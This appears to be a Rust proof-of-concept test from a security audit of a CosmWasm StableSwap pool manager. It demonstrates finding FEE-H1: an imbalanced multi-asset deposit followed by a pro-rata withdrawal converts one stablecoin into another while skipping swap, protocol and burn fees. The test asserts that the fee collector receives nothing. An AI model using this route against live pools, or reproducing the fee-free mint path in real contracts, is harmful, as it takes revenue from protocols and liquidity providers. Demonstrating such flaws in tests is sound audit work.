//! FEE-H1: StableSwap imbalanced multi-asset deposit + pro-rata withdraw is a fee-free swap.
//! provide_liquidity with [A: large, B: 1] goes down the multi-asset path, which mints
//! supply * (D1 - D0) / D0 with no imbalance fee; withdraw_liquidity refunds pro-rata with no fee.
//! The net effect converts A into B at the stable curve price while skipping swap/protocol/burn fees.
use std::cell::RefCell;

use cosmwasm_std::{coin, Addr, Decimal};

use amm::fee::{Fee, PoolFee};
use amm::pool_manager::PoolType;
use common_testing::multi_test::stargate_mock::StargateMock;

use crate::tests::suite::TestingSuite;

const A: &str = "uusdc";
const B: &str = "uusdt";
const POOL_ID: &str = "stable";
const RESERVE: u128 = 1_000_000_000_000; // 1e12 each side
const TRADE: u128 = 100_000_000_000; // 1e11 A

fn bal(suite: &mut TestingSuite, addr: &Addr, denom: &str) -> u128 {
    let out = RefCell::new(0u128);
    suite.query_balance(&addr.to_string(), denom.to_string(), |r| {
        *out.borrow_mut() = r.unwrap().amount.u128();
    });
    out.into_inner()
}

/// Fresh pool: 2-asset StableSwap amp 100, swap 0.3%, protocol 0.1%, burn 0.05%, seeded 1e12/1e12 by alice.
fn setup() -> (TestingSuite, Addr, String, String) {
    let mut suite = TestingSuite::default_with_balances(
        vec![
            coin(10 * RESERVE, A),
            coin(10 * RESERVE, B),
            coin(100_000u128, "uusd"),
            coin(100_000u128, "uom"),
        ],
        StargateMock::new("uom".to_string(), "8888".to_string()),
    );
    let creator = suite.creator();
    let alice = suite.senders[1].clone();
    let pool_fees = PoolFee {
        protocol_fee: Fee { share: Decimal::permille(1) },
        swap_fee: Fee { share: Decimal::permille(3) },
        burn_fee: Fee { share: Decimal::from_ratio(5u128, 10_000u128) },
        extra_fees: vec![],
    };
    suite.instantiate_default().add_one_epoch().create_pool(
        &creator,
        vec![A.to_string(), B.to_string()],
        vec![6u8, 6u8],
        pool_fees,
        PoolType::StableSwap { amp: 100 },
        Some(POOL_ID.to_string()),
        vec![coin(1000, "uusd"), coin(8888, "uom")],
        |r| {
            r.unwrap();
        },
    );
    let pid = format!("o.{POOL_ID}");
    let lp_denom = suite.get_lp_denom(pid.clone());
    suite.provide_liquidity(
        &alice,
        pid.clone(),
        None,
        None,
        None,
        None,
        vec![coin(RESERVE, A), coin(RESERVE, B)],
        |r| {
            r.unwrap();
        },
    );
    let bob = suite.senders[2].clone();
    (suite, bob, pid, lp_denom)
}

struct Res {
    a_spent: u128,
    b_gained: u128,
    collector_delta: u128,
}

fn collector_total(suite: &mut TestingSuite) -> u128 {
    let fc = suite.fee_collector_addr.clone();
    bal(suite, &fc, A) + bal(suite, &fc, B)
}

fn do_swap(amount: u128) -> Res {
    let (mut suite, bob, pid, _) = setup();
    let a0 = bal(&mut suite, &bob, A);
    let b0 = bal(&mut suite, &bob, B);
    let fc0 = collector_total(&mut suite);
    suite.swap(
        &bob,
        B.to_string(),
        None,
        Some(Decimal::percent(50)),
        None,
        pid,
        vec![coin(amount, A)],
        |r| {
            r.unwrap();
        },
    );
    Res {
        a_spent: a0 - bal(&mut suite, &bob, A),
        b_gained: bal(&mut suite, &bob, B) - b0,
        collector_delta: collector_total(&mut suite) - fc0,
    }
}

fn do_deposit_withdraw() -> Res {
    let (mut suite, bob, pid, lp_denom) = setup();
    let a0 = bal(&mut suite, &bob, A);
    let b0 = bal(&mut suite, &bob, B);
    let fc0 = collector_total(&mut suite);
    suite.provide_liquidity(
        &bob,
        pid.clone(),
        None,
        None,
        None,
        None,
        vec![coin(TRADE, A), coin(1, B)],
        |r| {
            r.unwrap();
        },
    );
    let lp = bal(&mut suite, &bob, &lp_denom);
    println!("bob minted {lp} LP");
    suite.withdraw_liquidity(&bob, pid, vec![coin(lp, &lp_denom)], |r| {
        r.unwrap();
    });
    assert_eq!(bal(&mut suite, &bob, &lp_denom), 0);
    Res {
        a_spent: a0 - bal(&mut suite, &bob, A),
        b_gained: bal(&mut suite, &bob, B) - b0,
        collector_delta: collector_total(&mut suite) - fc0,
    }
}

#[test]
fn scsi_fee_h1_stableswap_deposit_withdraw_bypasses_fees() {
    // Control: a normal Swap of 1e11 A pays fees, and the fee collector receives the protocol fee.
    let swap_full = do_swap(TRADE);
    println!(
        "control swap: spent {} A, got {} B, fee collector +{}",
        swap_full.a_spent, swap_full.b_gained, swap_full.collector_delta
    );
    assert!(swap_full.collector_delta > 0, "control: protocol fee must reach fee collector");

    // Attack: deposit [1e11 A, 1 B], withdraw all LP.
    let atk = do_deposit_withdraw();
    println!(
        "deposit+withdraw: spent {} A, got {} B (net of the 1 B deposited), fee collector +{}",
        atk.a_spent, atk.b_gained, atk.collector_delta
    );
    assert!(atk.b_gained > 0 && atk.a_spent > 0);

    // Fair comparison: a Swap of exactly the same A amount the attack consumed.
    let swap_same = do_swap(atk.a_spent);
    println!(
        "equivalent swap: spent {} A, got {} B, fee collector +{}",
        swap_same.a_spent, swap_same.b_gained, swap_same.collector_delta
    );

    // IMPACT: same A in, strictly more B out, and protocol receives nothing.
    assert_eq!(atk.collector_delta, 0, "deposit+withdraw route pays no protocol fee");
    assert!(swap_same.collector_delta > 0);
    assert!(
        atk.b_gained > swap_same.b_gained,
        "attack should beat Swap for the same input"
    );
    let saved = atk.b_gained - swap_same.b_gained;
    let saved_bps = saved * 10_000 / swap_same.b_gained;
    println!(
        "fee bypass: +{saved} B ({saved_bps} bps of output); rate attack {:.6} vs swap {:.6}",
        atk.b_gained as f64 / atk.a_spent as f64,
        swap_same.b_gained as f64 / swap_same.a_spent as f64
    );
    // Configured fees total 0.45% = 45 bps; the route should recover the vast majority of it.
    assert!(saved_bps >= 30, "expected >=30 bps saved, got {saved_bps}");
}
